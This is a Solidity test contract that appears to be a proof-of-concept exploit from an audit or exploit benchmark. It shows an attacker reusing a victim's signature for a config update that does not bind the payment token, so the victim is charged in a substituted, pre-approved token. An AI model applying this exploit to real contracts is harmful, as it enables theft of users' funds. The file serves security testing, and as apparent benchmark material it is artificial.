// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L04_r1 is ExhibitHarness {
    MockERC20 internal token2;
    address internal victim;
    address internal attacker;
    bytes32 internal pid;
    bytes32 internal reqId;

    string internal constant URL = "app.crestal.network";
    string internal constant PROPOSAL = "proposal";
    string internal constant CONFIG = "updated-config";
    uint256 internal constant COST = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = address(0xB0B);
        token2 = new MockERC20();
        pid = bytes32(uint256(0x1234));

        token2.mint(victim, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        _setupPayments();
        _setupVictimAgent();

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        token2.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = token2.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(token2), pid, reqId, CONFIG, sig);

        uint256 afterBal = token2.balanceOf(victim);
        assertEq(beforeBal - afterBal, COST, "victim not charged in substituted token");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setCreateAgentTokenCost(address(token2), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(token2), COST);
    }

    function _setupVictimAgent() private {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            pid,
            PROPOSAL,
            address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df),
            URL,
            address(mockToken)
        );
    }
}
